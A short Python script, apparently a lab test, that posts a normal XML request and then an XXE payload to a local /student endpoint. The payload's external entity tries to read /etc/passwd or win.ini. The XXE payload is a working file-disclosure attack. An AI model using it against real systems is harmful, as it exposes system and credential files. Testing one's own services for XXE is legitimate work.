import requests
import platform

url = "http://localhost:8080/student"

print("Test 1: Valid XML request")
normal = '''
<StudentData>
    <name>Alice</name>
</StudentData>'''
r1 = requests.post(url, data=normal, headers={'Content-Type': 'application/xml'})
print(r1.text)
print()

os = platform.system()

if os == "Windows":
  file_path = "file:///c:/windows/win.ini"
else:
  file_path = "file:///etc/passwd"

print(f"Test 2: XXE payload ({os} - {file_path})")
xxe = f'''
<!DOCTYPE StudentData [
  <!ENTITY xxe SYSTEM "{file_path}">
]>
<StudentData>
    <name>&xxe;</name>
</StudentData>'''
r2 = requests.post(url, data=xxe, headers={'Content-Type': 'application/xml'})
print(r2.text)
